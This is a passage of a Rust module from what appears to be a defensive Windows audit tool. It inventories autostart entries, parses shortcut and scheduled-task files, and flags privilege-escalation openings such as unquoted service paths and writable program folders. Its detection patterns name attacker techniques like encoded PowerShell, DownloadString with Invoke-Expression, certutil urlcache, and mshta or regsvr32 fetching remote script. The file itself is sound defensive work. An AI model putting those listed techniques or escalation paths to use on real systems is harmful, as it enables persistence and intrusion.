//! Phase 4: persistence. Everything that makes a program start by itself: services, Run keys,
//! startup folders, scheduled tasks, WMI event subscriptions, and the handful of registry values
//! that hook into sign-in, into every process or into the boot. The facts come from
//! `win::persist`; reading a command line, reading a task file and the judgement are here and
//! are tested on any machine.
//!
//! One check is shared with rcalink's `security_posture` and keeps its rating and title:
//! service paths with spaces and no quotes.

use crate::escalate::Step;
use crate::model::{Finding, Severity};

/// One thing that starts by itself.
#[derive(Clone, Debug, Default)]
pub struct Autorun {
    /// "service", "run key", "startup folder", "scheduled task", "wmi subscription"
    pub kind: &'static str,
    /// Its name: the service, the registry value, the task's path, the file in the startup folder.
    pub name: String,
    /// Where it is set: the registry key or the folder.
    pub location: String,
    /// "machine", or "user S-1-5-21-..." for something that belongs to one user.
    pub scope: String,
    /// The account it runs as, where that is set (services, tasks).
    pub account: String,
    /// What is started, as stored.
    pub command: String,
    /// The program file that starts (for a service hosted by Windows, its own DLL).
    pub target: String,
    pub exists: Option<bool>,
    /// "embedded", "catalog", "untrusted", "unsigned", "not checked"
    pub signature: &'static str,
    pub signer: Option<String>,
    /// Who below administrator level can change the target file.
    pub writers: Vec<String>,
    /// Who below administrator level can write to the target's folder (put a file there: the
    /// missing program itself, or a library next to the one that is there).
    pub folder_writers: Vec<String>,
    /// Who below administrator level can change the entry itself: a service's settings or its
    /// registry key.
    pub entry_writers: Vec<String>,
    /// For a service path with spaces and no quotes: the earlier program names Windows would try
    /// first, where somebody below administrator level can create that file.
    pub plantable_prefixes: Vec<(String, Vec<String>)>,
    pub enabled: bool,
    /// For a scheduled task: what starts it ("at startup, on a schedule"); empty otherwise.
    pub starts: String,
    /// For a scheduled task: the account's password is stored on this machine for it.
    pub stored_password: bool,
    /// For a service: "running", "stopped", ...
    pub state: &'static str,
}

/// A registry value or system file that hooks into sign-in, every process, or the boot.
#[derive(Clone, Debug, Default)]
pub struct Hook {
    pub what: &'static str,
    pub location: String,
    pub value: String,
    /// What a stock Windows has there, in words.
    pub normal: &'static str,
    pub odd: bool,
}

/// A COM class that a user's own registry sets where the machine already has one of the same
/// id: programs running as that user load the user's version instead of the machine's.
#[derive(Clone, Debug, Default)]
pub struct ComOverride {
    /// "user S-1-5-21-..."
    pub scope: String,
    pub clsid: String,
    /// What the user's entry loads (a DLL or a program).
    pub target: String,
    /// What the machine's entry loads.
    pub machine_target: String,
    pub exists: Option<bool>,
}

/// A place that starts things for everybody: who can add to it?
#[derive(Clone, Debug, Default)]
pub struct Place {
    pub what: &'static str,
    pub location: String,
    pub writers: Vec<String>,
}

#[derive(Clone, Debug, Default)]
pub struct Facts {
    pub autoruns: Vec<Autorun>,
    pub hooks: Vec<Hook>,
    pub places: Vec<Place>,
    pub com: Vec<ComOverride>,
    pub ps_profiles: Vec<PsProfile>,
    pub out_of_time: bool,
    /// SIDs nobody can act as at present (local groups without members): a way up open only to
    /// these is listed as a way up "not usable at present" and is not made a finding.
    pub nobody: Vec<String>,
    /// SIDs of the accounts in the local Administrators group. A way up open only to these is
    /// no way up for a normal user: it lets something running as that administrator skip the
    /// elevation prompt, and the finding is rated one step lower.
    pub admins: Vec<String>,
    /// The accounts named in `--privileged-list`; empty when none was given.
    pub privileged: Vec<String>,
}

#[derive(Clone, Debug)]
pub struct PsProfile {
    pub path: String,
    pub scope: &'static str,
    pub size: u64,
}

const PROGRAM_ENDINGS: &[&str] = &[".exe", ".dll", ".sys", ".com", ".bat", ".cmd", ".ps1", ".vbs", ".js", ".scr", ".msi", ".cpl", ".ocx", ".jar", ".lnk"];

/// The program a stored command line starts, and the rest of the line. Quoted paths, paths with
/// spaces and no quotes (as far as the first program ending), and bare names are all found.
pub fn split_command(command: &str) -> (String, String) {
    let c = command.trim();
    if let Some(rest) = c.strip_prefix('"') {
        return match rest.find('"') {
            Some(end) => (rest[..end].to_string(), rest[end + 1..].trim().to_string()),
            None => (rest.to_string(), String::new()),
        };
    }
    // A bare name (regsvr32, rundll32.exe) is the program; what follows is for it.
    let first = c.split_whitespace().next().unwrap_or("");
    if !first.contains('\\') && !first.contains('/') {
        return (first.to_string(), c[first.len()..].trim().to_string());
    }
    let lower = c.to_lowercase();
    let mut best: Option<usize> = None;
    for ending in PROGRAM_ENDINGS {
        let mut from = 0;
        while let Some(i) = lower[from..].find(ending) {
            let end = from + i + ending.len();
            // The ending counts when the name stops there: end of line, a space, or a comma (rundll32).
            if lower[end..].chars().next().is_none_or(|ch| ch == ' ' || ch == ',' || ch == '\t') {
                best = Some(best.map_or(end, |b| b.min(end)));
                break;
            }
            from = end;
        }
    }
    match best {
        Some(end) => (c[..end].to_string(), c[end..].trim().to_string()),
        None => match c.split_once(char::is_whitespace) {
            Some((first, rest)) => (first.to_string(), rest.trim().to_string()),
            None => (c.to_string(), String::new()),
        },
    }
}

fn file_name(path: &str) -> String {
    path.rsplit(['\\', '/']).next().unwrap_or(path).to_lowercase()
}

/// For a command that starts one of Windows' own launchers: the file the launcher is told to
/// load, which is the thing that really runs. `rundll32 x.dll,Entry`, `regsvr32 /s x.dll`,
/// `wscript x.vbs`, `powershell -File x.ps1`, `cmd /c x.bat`.
pub fn payload(command: &str) -> Option<String> {
    let (program, args) = split_command(command);
    // With or without ".exe": both are how these are written.
    let launcher = file_name(&program);
    let launcher = launcher.strip_suffix(".exe").unwrap_or(&launcher).to_string();
    let first_file = |args: &str, skip_switches: bool| -> Option<String> {
        let mut rest = args.trim();
        // Switches come first, one word each (/s, -NoProfile, //B): step over them.
        while skip_switches {
            let word = rest.split_whitespace().next().unwrap_or("");
            if word.is_empty() || !(word.starts_with('/') || word.starts_with('-')) || word.contains('\\') || word.contains(':') {
                break;
            }
            rest = rest[word.len()..].trim_start();
        }
        {
            if rest.is_empty() {
                return None;
            }
            let (item, _) = split_command(rest);
            return Some(item.trim_matches('"').to_string()).filter(|s| !s.is_empty());
        }
    };
    match launcher.as_str() {
        "rundll32" | "regsvr32" | "wscript" | "cscript" | "mshta" | "msiexec" => first_file(&args, true),
        "powershell" | "pwsh" => {
            let lower = args.to_lowercase();
            ["-file ", "-f "].iter().find_map(|sw| lower.find(sw).map(|i| i + sw.len())).and_then(|at| first_file(&args[at..], false))
        }
        "cmd" => {
            let lower = args.to_lowercase();
            ["/c ", "/k "].iter().find_map(|sw| lower.find(sw).map(|i| i + sw.len())).and_then(|at| first_file(args[at..].trim_start_matches('"'), false))
        }
        _ => None,
    }
}

/// What makes a stored command line look like an attacker's rather than an installer's.
pub fn suspicious(command: &str) -> Vec<&'static str> {
    let c = format!(" {} ", command.to_lowercase());
    let mut out = Vec::new();
    let powershell = c.contains("powershell") || c.contains("pwsh");
    if powershell && [" -enc ", " -e ", " -encodedcommand ", " -ec ", "frombase64string"].iter().any(|s| c.contains(s)) {
        out.push("PowerShell given its commands in encoded form");
    }
    if ["downloadstring", "downloadfile", "invoke-webrequest", " iwr ", "start-bitstransfer", "bitsadmin", "invoke-restmethod", "net.webclient"].iter().any(|s| c.contains(s)) || (c.contains("certutil") && (c.contains("urlcache") || c.contains("-decode"))) {
        out.push("fetches something from the network when it starts");
    }
    // "iex" as a word of its own: after a space, quote, bracket, semicolon or pipe.
    let iex = c.match_indices("iex").any(|(i, _)| c[..i].chars().next_back().is_some_and(|p| !p.is_alphanumeric()) && c[i + 3..].chars().next().is_some_and(|n| n == ' ' || n == '('));
    if iex || c.contains("invoke-expression") {
        out.push("runs text as code (Invoke-Expression)");
    }
    if (c.contains("mshta") || c.contains("rundll32")) && (c.contains("javascript:") || c.contains("vbscript:") || c.contains("http://") || c.contains("https://")) {
        out.push("a Windows launcher pointed at script or a web address");
    }
    if c.contains("regsvr32") && (c.contains("scrobj") || c.contains("/i:http")) {
        out.push("regsvr32 used to run a script from elsewhere");
    }
    if powershell && (c.contains("-windowstyle hidden") || c.contains("-w hidden") || c.contains("-nop ")) && (c.contains("http") || c.contains("-enc") || c.contains("iex")) {
        out.push("hidden PowerShell window");
    }
    out
}

/// What a shortcut (.lnk) starts, read from the file's own bytes.
#[derive(Clone, Debug, Default, PartialEq)]
pub struct Shortcut {
    /// The program or file it points at; empty when the shortcut names it only as a shell item
    /// (a Store app, a Control Panel page) or through Windows Installer.
    pub target: String,
    pub arguments: String,
    /// True for a shortcut Windows Installer resolves at the time it is used.
    pub installer: bool,
}

impl Shortcut {
    /// The shortcut as a command line: the program in quotes, then what it is given.
    pub fn command(&self) -> String {
        if self.arguments.is_empty() { self.target.clone() } else { format!("\"{}\" {}", self.target, self.arguments) }
    }
}

/// The file a shortcut's list of shell items leads to, where the list is a drive and then
/// folders and a file (the usual kind). Anything else (a Store app, a Control Panel page, a
/// network place) gives None: the list is not a path then.
fn shell_items_path(list: &[u8]) -> Option<String> {
    let u16_at = |b: &[u8], at: usize| b.get(at..at + 2).map(|s| u16::from_le_bytes([s[0], s[1]]) as usize);
    let ansi = |b: &[u8]| -> String { b.iter().take_while(|c| **c != 0).map(|c| *c as char).collect() };
    let wide = |b: &[u8]| -> String { String::from_utf16_lossy(&b.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).take_while(|u| *u != 0).collect::<Vec<_>>()) };
    let mut path = String::new();
    let mut at = 0;
    while let Some(size) = u16_at(list, at).filter(|s| *s >= 3) {
        let item = list.get(at..at + size)?;
        match item[2] & 0x70 {
            0x10 => {} // the root: This PC
            0x20 => path = ansi(item.get(3..)?), // a drive, as "C:\"
            0x30 if !path.is_empty() => {
                // A folder or file: its short name first, then (in a block of its own) the long one.
                let (short, mut after) = if item[2] & 0x04 != 0 {
                    let s = wide(item.get(14..)?);
                    let len = 14 + 2 * (s.encode_utf16().count() + 1);
                    (s, len)
                } else {
                    let s = ansi(item.get(14..)?);
                    let len = 14 + s.len() + 1;
                    (s, len)
                };
                after += after % 2;
                let long = (item.get(after + 4..after + 8) == Some(&[0x04, 0x00, 0xEF, 0xBE])).then(|| u16_at(item, after + 16)).flatten().filter(|off| *off >= 18).and_then(|off| item.get(after + off..)).map(wide).filter(|n| !n.is_empty());
                if !path.ends_with('\\') {
                    path.push('\\');
                }
                path.push_str(&long.unwrap_or(short));
            }
            _ => return None,
        }
        at += size;
    }
    Some(path).filter(|p| p.len() > 3)
}

/// Reads a shortcut file (the Shell Link format Windows documents as MS-SHLLINK). Returns None
/// when the bytes are not a shortcut. Nothing is followed or opened: only the file is read.
pub fn parse_shortcut(b: &[u8]) -> Option<Shortcut> {
    let u16_at = |at: usize| b.get(at..at + 2).map(|s| u16::from_le_bytes([s[0], s[1]]) as usize);
    let u32_at = |at: usize| b.get(at..at + 4).map(|s| u32::from_le_bytes([s[0], s[1], s[2], s[3]]) as usize);
    // The header is 76 bytes and starts with its own size and the shortcut class id.
    if u32_at(0)? != 0x4C || b.get(4..20)? != [0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46] {
        return None;
    }
    let flags = u32_at(20)?;
    let has = |bit: u32| flags & (1 << bit) != 0;
    let unicode = has(7);
    let ansi = |at: usize| -> String { b.get(at..).map(|s| s.iter().take_while(|c| **c != 0).map(|c| *c as char).collect()).unwrap_or_default() };
    let wide = |at: usize| -> String {
        let units: Vec<u16> = b.get(at..).unwrap_or(&[]).chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).take_while(|u| *u != 0).collect();
        String::from_utf16_lossy(&units)
    };
    let mut at = 76;
    // The target as a list of shell items: used last, when nothing below names a file.
    let mut items: Option<&[u8]> = None;
    if has(0) {
        let size = u16_at(at)?;
        items = b.get(at + 2..at + 2 + size);
        at += 2 + size;
    }
    let mut out = Shortcut::default();
    if has(1) {
        let size = u32_at(at)?;
        let header = u32_at(at + 4)?;
        let info = u32_at(at + 8)?;
        let suffix = if header >= 0x24 && u32_at(at + 32)? != 0 { wide(at + u32_at(at + 32)?) } else { ansi(at + u32_at(at + 24)?) };
        if info & 1 != 0 {
            // A file on a local drive: the base path, then what follows it.
            let base = if header >= 0x24 && u32_at(at + 28)? != 0 { wide(at + u32_at(at + 28)?) } else { ansi(at + u32_at(at + 16)?) };
            out.target = format!("{base}{suffix}");
        } else if info & 2 != 0 {
            // A file on a share: the share's name, then the path under it.
            let net = at + u32_at(at + 20)?;
            let name_at = u32_at(net + 8)?;
            let share = if name_at > 0x14 && u32_at(net + 20)? != 0 { wide(net + u32_at(net + 20)?) } else { ansi(net + name_at) };
            out.target = if suffix.is_empty() { share } else { format!("{}\\{suffix}", share.trim_end_matches('\\')) };
        }
        at += size;
    }
    // Up to five texts follow, each with its length first: name, relative path, working folder,
    // arguments, icon. Only the arguments are kept.
    for bit in 2..=6u32 {
        if !has(bit) {
            continue;
        }
        let count = u16_at(at)?;
        let bytes = if unicode { count * 2 } else { count };
        let raw = b.get(at + 2..at + 2 + bytes)?;
        if bit == 5 {
            out.arguments = if unicode { String::from_utf16_lossy(&raw.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect::<Vec<_>>()) } else { raw.iter().map(|c| *c as char).collect() };
            out.arguments = out.arguments.trim().to_string();
        }
        at += 2 + bytes;
    }
    // Extra blocks: the target written with environment variables, and the Windows Installer mark.
    while let Some(size) = u32_at(at) {
        if size < 8 {
            break;
        }
        match u32_at(at + 4)? {
            0xA000_0001 if out.target.is_empty() => {
                let w = wide(at + 8 + 260);
                out.target = if w.is_empty() { ansi(at + 8) } else { w };
            }
            0xA000_0006 => out.installer = true,
            _ => {}
        }
        at += size;
    }
    if out.target.is_empty() && !out.installer {
        out.target = items.and_then(shell_items_path).unwrap_or_default();
    }
    Some(out)
}

/// The value Windows keeps for an entry the user switched off in Task Manager's or Settings'
/// startup list (under Explorer\StartupApproved): the first byte is odd when it is off.
pub fn switched_off(value: &[u8]) -> bool {
    value.first().is_some_and(|b| b & 1 == 1)
}

/// A stored command that names a program to run, as opposed to a marker some installers leave
/// in the same value ("U", "/UserInstall").
pub fn names_a_program(command: &str) -> bool {
    let c = command.trim();
    let (program, _) = split_command(c);
    let lower = program.to_lowercase();
    !program.is_empty() && !program.starts_with('/') && (program.contains('\\') || c.starts_with('"') || c.starts_with('%') || PROGRAM_ENDINGS.iter().any(|e| lower.ends_with(e)) || matches!(lower.as_str(), "rundll32" | "regsvr32" | "cmd" | "powershell" | "pwsh" | "wscript" | "cscript" | "mshta" | "msiexec"))
}

/// The library a Winsock transport provider's catalog entry names: the entry is a block of
/// bytes that starts with the path as plain text, ending at the first zero byte.
pub fn winsock_library(item: &[u8]) -> Option<String> {
    let text: String = item.iter().take(260).take_while(|b| **b != 0).map(|b| *b as char).collect();
    Some(text.trim().to_string()).filter(|t| !t.is_empty() && t.is_ascii())
}

/// A path written as a `file:///C:/x/y` address, as a path; anything else as it is.
pub fn file_url(s: &str) -> String {
    let t = s.trim();
    match t.get(..8).filter(|p| p.eq_ignore_ascii_case("file:///")) {
        Some(_) => t[8..].replace('/', "\\").replace("%20", " "),
        None => t.to_string(),
    }
}

/// Office's `LoadBehavior` for an add-in: bit 2 set means it is loaded when the program starts.
pub fn addin_loads_at_start(load: Option<u32>) -> bool {
    load.is_some_and(|l| l & 2 != 0)
}

/// The same value in words, for the record.
pub fn addin_load_words(load: Option<u32>) -> &'static str {
    match load {
        Some(l) if l & 2 != 0 => "loads when the Office program starts",
        Some(l) if l & (8 | 16) != 0 => "loads when it is asked for",
        Some(_) => "switched off",
        None => "no load setting",
    }
}

/// The libraries Windows loads into its own services or tools because a registry value names
/// them: (kind, finding id, technique).
pub const SYSTEM_LIBRARIES: &[(&str, &str, &str)] = &[
    ("print monitor", "HF-PERS-PRINT-MONITOR", "T1547.010"),
    ("print processor", "HF-PERS-PRINT-PROCESSOR", "T1547.012"),
    ("time provider", "HF-PERS-TIME-PROVIDER", "T1547.003"),
    ("netsh helper", "HF-PERS-NETSH-HELPER", "T1546.007"),
    ("winsock provider", "HF-PERS-WINSOCK-PROVIDER", "T1546"),
];

/// A place every user can write to, where nothing that starts by itself for the whole machine belongs.
pub fn user_writable_place(path: &str) -> bool {
    let p = path.to_lowercase();
    p.contains("\\appdata\\") || p.contains("\\users\\public\\") || p.contains("\\temp\\") || p.contains("\\downloads\\") || (p.len() > 2 && p[2..].starts_with("\\programdata\\") && p.matches('\\').count() == 2)
}

/// `security_posture`'s rule: a drive path with a space, no quotes, an .exe, not under Windows.
pub fn unquoted_with_spaces(command: &str) -> bool {
    let c = command.trim();
    let b = c.as_bytes();
    if c.starts_with('"') || b.len() < 4 || !b[0].is_ascii_alphabetic() || b[1] != b':' || b[2] != b'\\' {
        return false;
    }
    let lower = c.to_lowercase();
    if lower[2..].starts_with("\\windows\\") {
        return false;
    }
    // The stretch before any quote must hold a space and, after it, ".exe".
    let plain = lower.split('"').next().unwrap_or("");
    plain.find(' ').is_some_and(|sp| plain[sp..].contains(".exe"))
}

/// For a path with spaces and no quotes, the program names Windows tries before the real one:
/// `C:\Program Files\My App\svc.exe` gives `C:\Program.exe` and `C:\Program Files\My.exe`.
pub fn unquoted_candidates(command: &str) -> Vec<String> {
    if !unquoted_with_spaces(command) {
        return Vec::new();
    }
    let (program, _) = split_command(command);
    program.match_indices(' ').map(|(i, _)| format!("{}.exe", &program[..i])).collect()
}

/// Who an entry runs as, in words for a way up.
fn becomes(a: &Autorun) -> String {
    match a.kind {
        "service" | "scheduled task" | "wmi subscription" | "print monitor" | "print processor" | "time provider" => {
            let acct = a.account.trim();
            if acct.is_empty() || acct.eq_ignore_ascii_case("LocalSystem") || acct == "S-1-5-18" || acct.eq_ignore_ascii_case("SYSTEM") || acct.eq_ignore_ascii_case("NT AUTHORITY\\SYSTEM") {
                "SYSTEM".into()
            } else {
                acct.to_string()
            }
        }
        "netsh helper" => "whoever runs netsh next (administrators and management scripts do)".into(),
        "winsock provider" => "every account whose programs use the network, SYSTEM included".into(),
        "shell extension" if a.scope == "machine" => "every user who signs in (it is loaded into their Explorer)".into(),
        _ if a.scope == "machine" => "whoever signs in next (administrators included)".into(),
        _ => a.scope.clone(),
    }
}

fn when(a: &Autorun) -> &'static str {
    match a.kind {
        "service" => "when the service next starts",
        "scheduled task" => "when the task next runs",
        "print monitor" | "print processor" => "when the print spooler next starts",
        "time provider" => "when the Windows Time service next starts",
        "netsh helper" => "when netsh is next run",
        "winsock provider" => "when a program next uses the network",
        "shell extension" => "when Explorer next starts or a right-click menu is next opened",
        "screensaver" => "when the user is next idle",
        _ => "at the next sign-in",
    }
}

/// Writers other than the account the entry runs as: changing your own program is no way up.
fn others(a: &Autorun, writers: &[String]) -> Vec<String> {
    let acct = a.account.trim().to_lowercase();
    writers.iter().filter(|w| acct.is_empty() || !(w.to_lowercase().starts_with(&format!("{acct} (")) || w.to_lowercase().contains(&format!("({acct})")))).cloned().collect()
}

fn machine_wide(a: &Autorun) -> bool {
    a.scope == "machine" || a.kind == "service"
}

/// Every way up that the things starting by themselves offer.
pub fn escalations(f: &Facts) -> Vec<Step> {
    let mut out = Vec::new();
    for a in f.autoruns.iter().filter(|a| a.enabled && machine_wide(a)) {
        let label = format!("{} {}: {}", a.kind, a.name, a.target);
        let mut push = |who: Vec<String>, s: Step| {
            if !who.is_empty() {
                out.push(Step { who, becomes: becomes(a), when: when(a), ..s });
            }
        };
        push(others(a, &a.writers), Step { via: "the program file can be replaced", object: label.clone(), ..Default::default() });
        // A task's file under System32\Tasks is not asked about: Windows keeps a hash of it in the
        // registry and will not run a file changed behind its back, and stock Windows 11 gives
        // Users full control of at least one (MareBackup). Seen on a real PC 2026-12-09.
        if a.kind == "service" {
            push(others(a, &a.entry_writers), Step { via: "the service's settings can be changed", object: format!("service {}", a.name), ..Default::default() });
        }
        if a.exists == Some(false) {
            push(others(a, &a.folder_writers), Step { via: "the program is missing and its folder is writable", object: label.clone(), ..Default::default() });
        } else if a.writers.is_empty() {
            // Not already listed for the file itself.
            push(others(a, &a.folder_writers), Step { via: "a library can be put next to the program (its folder is writable)", object: label.clone(), ..Default::default() });
        }
        for (candidate, who) in &a.plantable_prefixes {
            push(others(a, who), Step { via: "path without quotes: an earlier program name can be created", object: format!("service {}: {candidate}", a.name), ..Default::default() });
        }
    }
    for p in f.places.iter().filter(|p| !p.writers.is_empty()) {
        out.push(Step { who: p.writers.clone(), becomes: "whoever signs in next (administrators included)".into(), via: "can add a program that starts for everybody", object: format!("{}: {}", p.what, p.location), when: "at the next sign-in" });
    }
    out
}

/// What a scheduled task's file says, as far as it matters here.
#[derive(Clone, Debug, Default, PartialEq)]
pub struct Task {
    /// Program and arguments of each "start a program" action.
    pub actions: Vec<(String, String)>,
    /// Actions that call a COM class instead of starting a program.
    pub com_actions: u32,
    pub user: String,
    pub author: String,
    pub enabled: bool,
    pub hidden: bool,
    /// What starts it, in words: "at startup", "at sign-in", "on a schedule", ...
    pub triggers: Vec<&'static str>,
    /// How the task signs in as its account, as the file says: `Password` means the account's
    /// password is stored on this machine for it.
    pub logon_type: String,
    /// Runs with the account's full rights where it has them.
    pub highest: bool,
}

fn unescape(s: &str) -> String {
    s.replace("&lt;", "<").replace("&gt;", ">").replace("&quot;", "\"").replace("&apos;", "'").replace("&amp;", "&")
}

/// The text between `<tag>` and `</tag>`, first one at or after `from`. Returns it with the
/// position just past the closing tag.
fn element<'a>(xml: &'a str, tag: &str, from: usize) -> Option<(&'a str, usize)> {
    let open = format!("<{tag}>");
    let close = format!("</{tag}>");
    let start = xml[from..].find(&open)? + from + open.len();
    let end = xml[start..].find(&close)? + start;
    Some((&xml[start..end], end + close.len()))
}

/// Reads a task file (the XML Windows keeps under System32\Tasks). It takes what it needs by
/// element name; it is not an XML parser and does not need to be for files Windows wrote.
pub fn parse_task(xml: &str) -> Task {
    let mut t = Task { enabled: true, ..Default::default() };
    let one = |tag: &str| element(xml, tag, 0).map(|(s, _)| unescape(s.trim())).unwrap_or_default();
    t.author = one("Author");
    // The account is in <Principals>; <UserId> also appears in triggers, so look inside.
    let principals = element(xml, "Principals", 0).map(|(s, _)| s).unwrap_or("");
    t.user = element(principals, "UserId", 0).or_else(|| element(principals, "GroupId", 0)).map(|(s, _)| unescape(s.trim())).unwrap_or_default();
    let settings = element(xml, "Settings", 0).map(|(s, _)| s).unwrap_or("");
    t.enabled = element(settings, "Enabled", 0).is_none_or(|(s, _)| s.trim().eq_ignore_ascii_case("true"));
    t.hidden = element(settings, "Hidden", 0).is_some_and(|(s, _)| s.trim().eq_ignore_ascii_case("true"));
    t.logon_type = element(principals, "LogonType", 0).map(|(s, _)| s.trim().to_string()).unwrap_or_default();
    t.highest = element(principals, "RunLevel", 0).is_some_and(|(s, _)| s.trim().eq_ignore_ascii_case("HighestAvailable"));
    // Each kind of trigger once, in the order Windows writes them.
    let triggers = element(xml, "Triggers", 0).map(|(s, _)| s).unwrap_or("");
    for (tag, words) in [("<BootTrigger", "at startup"), ("<LogonTrigger", "at sign-in"), ("<CalendarTrigger", "on a schedule"), ("<TimeTrigger", "at a set time"), ("<IdleTrigger", "when the machine is idle"), ("<EventTrigger", "when an event is logged"), ("<RegistrationTrigger", "when the task is created or changed"), ("<SessionStateChangeTrigger", "on a change of session (lock or unlock or connect)"), ("<WnfStateChangeTrigger", "on a system state change")] {
        if triggers.contains(tag) {
            t.triggers.push(words);
        }
    }
    let actions = xml.find("<Actions").map(|i| &xml[i..]).unwrap_or("");
    let mut at = 0;
    while let Some((exec, next)) = element(actions, "Exec", at) {
        let command = element(exec, "Command", 0).map(|(s, _)| unescape(s.trim())).unwrap_or_default();
        let args = element(exec, "Arguments", 0).map(|(s, _)| unescape(s.trim())).unwrap_or_default();
        t.actions.push((command, args));
        at = next;
    }
    t.com_actions = actions.matches("<ComHandler>").count() as u32;
    t
}

/// Signed as part of Windows itself (not merely by Microsoft on another maker's behalf).
pub fn windows_signed(signature: &str, signer: Option<&str>) -> bool {
    matches!(signature, "embedded" | "catalog") && signer.is_some_and(|s| (s.starts_with("Microsoft Windows") || s == "Microsoft Corporation") && s != "Microsoft Windows Hardware Compatibility Publisher")
}

fn finding(id: &'static str, severity: Severity, title: &str, evidence: String, why: &'static str, fix: &'static str, attack: &'static str, shared: &'static str) -> Finding {
    Finding { id, severity, title: title.into(), evidence, why, fix, attack, section: "persistence", shared }
}

fn show(a: &Autorun) -> String {
    let what = if a.target.is_empty() || a.command.to_lowercase().contains(&a.target.to_lowercase()) { a.command.clone() } else { format!("{} -> {}", a.command, a.target) };
    format!("{} {} [{}{}]: {}", a.kind, a.name, a.scope, if a.account.is_empty() { String::new() } else { format!(", as {}", a.account) }, what)
}

fn joined(mut v: Vec<String>, max: usize) -> String {
    v.sort();
    v.dedup();
    let more = v.len().saturating_sub(max);
    let mut s = v.into_iter().take(max).collect::<Vec<_>>().join(" | ");
    if more > 0 {
        s.push_str(&format!(" | and {more} more (see the AUTORUN lines)"));
    }
    s
}

pub fn judge(f: &Facts) -> Vec<Finding> {
    let mut out = Vec::new();
    let live: Vec<&Autorun> = f.autoruns.iter().filter(|a| a.enabled).collect();

    // The same file as the machine's entry is a repeat, not a replacement.
    let com: Vec<String> = f.com.iter().filter(|c| !c.target.trim_matches('"').eq_ignore_ascii_case(c.machine_target.trim_matches('"'))).map(|c| format!("{} [{}]: {}{} (the machine's entry: {})", c.clsid, c.scope, c.target, if c.exists == Some(false) { " (file not there)" } else { "" }, if c.machine_target.is_empty() { "(no file named)" } else { &c.machine_target })).collect();
    if !com.is_empty() {
        out.push(finding(
            "HF-PERS-COM-OVERRIDE",
            Severity::Medium,
            "A user's registry replaces COM class(es) the machine already defines",
            joined(com, 15),
            "Programs ask Windows for components by id. An entry in the user's own registry wins over the machine's, so whatever it names is loaded into every program of that user that asks for the id: at sign-in, by Explorer, by scheduled tasks. It needs no administrator rights to set and is a known way to stay on a machine. Some installers do it for honest reasons.",
            "Look at each file named: who made it, is it signed, is the program it belongs to installed. Delete the entry under HKCU\\Software\\Classes\\CLSID if it does not belong.",
            "T1546.015",
            "",
        ));
    }
    let hooks: Vec<String> = f.hooks.iter().filter(|h| h.odd).map(|h| format!("{}: {} (normally {}) in {}", h.what, if h.value.is_empty() { "(empty)" } else { &h.value }, h.normal, h.location)).collect();
    if !hooks.is_empty() {
        out.push(finding(
            "HF-PERS-HOOK",
            Severity::High,
            "A setting that hooks into sign-in, every program or the boot is not as Windows ships it",
            joined(hooks, 20),
            "These few values decide what runs at every sign-in, inside every process, or before Windows is up. Almost nothing legitimate changes them; they are among the first places an intruder who wants to stay puts a program.",
            "Find out what set each. Restore the normal value unless a product you know needs it (some security and accessibility tools do).",
            "T1547",
            "",
        ));
    }
    let profiles: Vec<String> = f.ps_profiles.iter().map(|p| format!("{} ({}, {} bytes)", p.path, p.scope, p.size)).collect();
    if !profiles.is_empty() {
        let machine_wide = f.ps_profiles.iter().any(|p| p.scope.starts_with("all users"));
        out.push(finding(
            "HF-PERS-PS-PROFILE",
            if machine_wide { Severity::Medium } else { Severity::Low },
            "PowerShell profile script(s) exist and run when PowerShell starts",
            joined(profiles, 10),
            "A PowerShell profile runs before every session. A machine-wide profile (in the PowerShell install folder) runs for every user. An attacker or insider who can write one controls what every PowerShell session does, invisibly.",
            "Open each file and read it. Machine-wide profiles need a reason. A user profile is normal if the user set it up; odd if they did not.",
            "T1546.013",
            "",
        ));
    }
    // Libraries a registry value makes Windows load into its own services or tools. Windows'
    // own are counted; anything else is named, and rated by whether anybody vouches for it.
    for (kind, id, technique) in SYSTEM_LIBRARIES {
        let other: Vec<&&Autorun> = live.iter().filter(|a| a.kind == *kind && a.exists != Some(false) && !windows_signed(a.signature, a.signer.as_deref())).collect();
        if other.is_empty() {
            continue;
        }
        let unvouched = other.iter().any(|a| matches!(a.signature, "unsigned" | "untrusted")) || other.iter().any(|a| user_writable_place(&a.target));
        let items: Vec<String> = other.iter().map(|a| format!("{}: {} ({})", a.name, a.target, match (a.signature, a.signer.as_deref()) { ("embedded" | "catalog", Some(s)) => format!("signed by {s}"), (s, _) => s.to_string() })).collect();
        out.push(Finding {
            id,
            severity: if unvouched { Severity::High } else { Severity::Low },
            title: format!("A {} that is not part of Windows is registered", kind.replace("winsock", "Winsock")),
            evidence: joined(items, 15),
            why: match *kind {
                "print monitor" | "print processor" => "The print spooler loads every library registered here, as SYSTEM, each time it starts, and keeps it loaded. Printer makers register their own; it is also a known way to have code run as SYSTEM at every boot without a service or task of its own. One with no trusted signature has nobody vouching for it.",
                "winsock provider" => "Windows loads every Winsock provider into each program that uses the network: browsers, mail, and system services too. A name-lookup provider sees every name a program asks for; a protocol provider sits in the path of the traffic itself. Windows ships its own; a few products add one (older network software, some filters). Because it is loaded everywhere, a provider nobody vouches for is code in every networked program on the machine, and Windows refuses to load one into its protected processes, which the events section shows as refused loads.",
                "time provider" => "The Windows Time service loads every enabled library registered as a time provider when it starts. Windows ships two and Hyper-V a third; anything else there runs inside a system service at every boot.",
                _ => "netsh loads every helper library registered here each time it is run, with the rights of whoever runs it, and administrators and management scripts run netsh often. Windows registers about twenty of its own; another one is code that runs whenever netsh does.",
            },
            fix: "Identify the product each belongs to. Remove the registry entry (and the file) of any that belongs to nothing installed; the AUTORUN lines give the key.",
            attack: technique,
            section: "persistence",
            shared: "",
        });
    }
    // Office: add-ins that are not Microsoft's and load with the program, and files in the
    // folders Word and Excel open at every start.
    let addins: Vec<String> = live.iter().filter(|a| a.kind == "office add-in" && a.exists != Some(false) && !a.signer.as_deref().is_some_and(|s| s.starts_with("Microsoft ")) ).map(|a| format!("{} [{}]: {} ({})", a.name, a.scope, if a.target.is_empty() { "(no file named)" } else { &a.target }, match (a.signature, a.signer.as_deref()) { ("embedded" | "catalog", Some(s)) => format!("signed by {s}"), (s, _) => s.to_string() })).collect();
    if !addins.is_empty() {
        out.push(finding(
            "HF-PERS-OFFICE-ADDIN",
            Severity::Info,
